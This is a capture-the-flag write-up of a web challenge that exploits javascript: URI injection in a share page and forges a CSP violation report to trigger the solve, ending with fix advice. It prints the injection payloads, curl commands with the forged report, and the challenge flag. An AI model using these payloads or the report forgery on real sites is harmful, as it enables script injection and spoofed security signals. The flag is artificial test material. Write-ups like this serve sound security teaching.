# FieldPlay — JavaScript URI Injection & CSP Report Abuse

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Unsafe URL Scheme Handling / JavaScript URI Injection  
**Additional Weakness:** CSP Report-Only / Client-Side Trust Abuse  
**Flag:** `WEBVERSE{286a7913158dc34da1a8dbc94071f5a6}`

---

## 1. Challenge Overview

FieldPlay is an event-sharing application that allows users to share event links through a dedicated share page.

The share page accepts two URL parameters:

- `title` — The event title.
- `url` — The destination URL.

The challenge involved investigating how these parameters were reflected in the generated HTML and understanding the application's Content Security Policy (CSP) behavior.

The objective was to identify a vulnerability in the share functionality and retrieve the hidden flag.

## 2. Reconnaissance

I started by exploring the homepage, which listed several events with individual Share buttons.

Each Share button redirected to an endpoint similar to:

```text
/share.php?title=Riverside+Jazz+Night&url=https://fieldplay.test/e/riverside-jazz
```

Visiting `/share.php` revealed several interesting components.

### Session Cookie

The application issued a session cookie:

```text
fp_sid
```

The cookie was configured with:

- HttpOnly
- SameSite=Lax

### Hidden Solve Banner

The page contained a hidden HTML element:

```html
<div id="fp-solve" class="solve" hidden>
```

### JavaScript Polling

The page also loaded:

```text
/static/js/poll.js
```

After inspecting the JavaScript, I discovered that it periodically requested:

```javascript
fetch("/__status.php", {
    credentials: "include"
})
```

The endpoint initially returned:

```json
{
    "solved": false,
    "flag": null
}
```

This suggested that the application had a server-side solve condition that could be triggered through some interaction.

## 3. Analyzing the Content Security Policy

The response headers contained:

```http
Content-Security-Policy-Report-Only:
default-src 'self';
script-src 'self';
style-src 'self';
font-src 'self';
img-src 'self' data:;
base-uri 'none';
form-action 'self';
report-uri /__csp-report.php
```

The important detail was:

```http
Content-Security-Policy-Report-Only
```

Unlike an enforcing CSP, a Report-Only policy does not block violating content.

Instead, the browser allows the action while generating a CSP violation report.

The report was configured to be sent to:

```text
/__csp-report.php
```

This became an important part of the exploitation path.

## 4. Identifying the URL Injection Vulnerability

I tested both parameters to understand how the application handled user input.

### 4.1 Title Parameter

I attempted HTML injection through the title parameter:

```html
<script>alert(1)</script>
```

However, the application properly escaped the HTML.

The reflected output looked like:

```html
&ldquo;&lt;script&gt;alert(1)&lt;/script&gt;&rdquo;
```

Therefore, ordinary script injection through the title parameter was unsuccessful.

### 4.2 URL Parameter

Next, I focused on the `url` parameter.

The application neutralized quotes and angle brackets, preventing a conventional HTML attribute breakout.

However, it did not validate the URL scheme.

Testing the following value:

```text
javascript:alert(1)
```

produced:

```html
<a id="sharelink" class="openlink"
   href="javascript:alert(1)">Open link</a>
```

This was the critical finding.

Although the URL was reflected safely enough to prevent attribute breakout, the application allowed an unsafe JavaScript URI.

When a user clicks the Open link element, the JavaScript URI executes in the context of the FieldPlay origin.

## 5. Understanding the Exploitation Chain

The vulnerability involved multiple security weaknesses working together:

1. The application accepted an unrestricted URL scheme.
2. A `javascript:` URI was reflected into the `href` attribute.
3. The CSP was configured in Report-Only mode, so it did not block the JavaScript URI.
4. The browser generated a CSP violation report.
5. The backend accepted a matching report as the solve condition.
6. The status endpoint returned the flag once the session was marked solved.

This meant the challenge was not simply about reflected JavaScript execution. The CSP reporting mechanism was also part of the intended solve path.

## 6. Exploitation

### Step 1 — Construct a Malicious Share URL

I created a share URL containing a JavaScript URI:

```text
https://dfc88bdc-8469-fieldplay-a0c44.mystery-challenges.webverselabs-pro.com/share.php?title=Film+in+the+Park&url=javascript:alert(document.domain)
```

The page generated an Open link element containing the supplied JavaScript URI.

### Step 2 — Obtain a Session

I initialized a session and stored its cookie:

```bash
BASE="https://dfc88bdc-8469-fieldplay-a0c44.mystery-challenges.webverselabs-pro.com"

curl -s -c /tmp/cj.txt -b /tmp/cj.txt \
"$BASE/share.php?title=x&url=javascript:alert(1)" \
> /dev/null
```

I then checked the initial solve status:

```bash
curl -s -b /tmp/cj.txt "$BASE/__status.php"
```

Response:

```json
{
  "solved": false,
  "flag": null
}
```

### Step 3 — Trigger the CSP Report

In a browser, clicking the Open link executes the JavaScript URI and generates a CSP violation report.

The report is sent to:

```text
/__csp-report.php
```

I also reproduced the server-side solve condition by submitting the matching report using curl:

```bash
curl -s -b /tmp/cj.txt -X POST \
  -H 'Content-Type: application/csp-report' \
  --data '{
    "csp-report": {
      "document-uri": "https://dfc88bdc-8469-fieldplay-a0c44.mystery-challenges.webverselabs-pro.com/share.php",
      "violated-directive": "script-src",
      "blocked-uri": "javascript:alert(1)"
    }
  }' \
  "$BASE/__csp-report.php"
```

The important point was that the report had to contain the expected document URI, violated directive, and blocked URI.

### Step 4 — Retrieve the Flag

After submitting the matching report, I queried the status endpoint again:

```bash
curl -s -b /tmp/cj.txt "$BASE/__status.php"
```

The response confirmed that the challenge had been solved:

```json
{
  "solved": true,
  "flag": "WEBVERSE{286a7913158dc34da1a8dbc94071f5a6}"
}
```

The frontend polling script also detected the solved state and automatically displayed the hidden solve banner.

## 7. Verifying the Solve Condition

I tested different report contents to understand how the backend validated CSP reports.

| Report Condition | Result |
|---|---|
| Empty body / `{}` | Not solved |
| Missing `document-uri` | Not solved |
| Different document host | Not solved |
| Directive other than `script-src` | Not solved |
| `blocked-uri` pointing to an HTTPS URL | Not solved |
| Correct `/share.php` document URI | Required |
| `script-src` violation | Required |
| `javascript:` blocked URI | Required |

These tests showed that the backend checked specific report fields instead of accepting arbitrary POST requests.

The intended browser interaction generated the required report naturally, although submitting an equivalent report directly also satisfied the server-side condition.

## 8. Final Flag

```text
WEBVERSE{286a7913158dc34da1a8dbc94071f5a6}
```

## 9. Root Cause

The primary vulnerability was insufficient URL scheme validation.

The application escaped the URL for HTML attribute context but did not verify whether the supplied URL used a safe scheme.

HTML escaping alone does not prevent dangerous URI schemes such as:

```text
javascript:
data:
vbscript:
```

The application also trusted client-submitted CSP report contents as a challenge completion signal without independently verifying the underlying browser interaction.

## 10. Recommended Fix

### 10.1 Validate URL Schemes

Only allow trusted URL schemes, such as HTTPS, and explicitly permitted relative paths.

Example PHP validation:

```php
$u = trim($url);

if (
    !preg_match('#^https://#i', $u) &&
    !str_starts_with($u, '/')
) {
    $u = '';
}
```

A production implementation should additionally parse the URL, reject control characters, validate the hostname, and ensure relative paths cannot become protocol-relative external URLs.

### 10.2 Use an Enforcing CSP

Replace Report-Only mode with an enforcing Content Security Policy where appropriate:

```http
Content-Security-Policy:
default-src 'self';
script-src 'self';
object-src 'none';
base-uri 'none';
form-action 'self';
```

### 10.3 Do Not Trust Client-Submitted Reports

CSP reports are useful for security monitoring, but they should not be treated as proof that a particular browser interaction genuinely occurred.

The backend should not grant privileges or mark security-sensitive operations complete solely because a client submitted a matching report.

## 11. Key Takeaway

This challenge demonstrated how unsafe URL scheme handling can introduce JavaScript URI injection even when traditional HTML attribute breakout is prevented.

It also highlighted an important distinction between an enforcing CSP and a Report-Only CSP.

**HTML escaping does not replace URL validation, and security reports should never be blindly trusted as proof of execution.**

---

**Flag:** `WEBVERSE{286a7913158dc34da1a8dbc94071f5a6}`
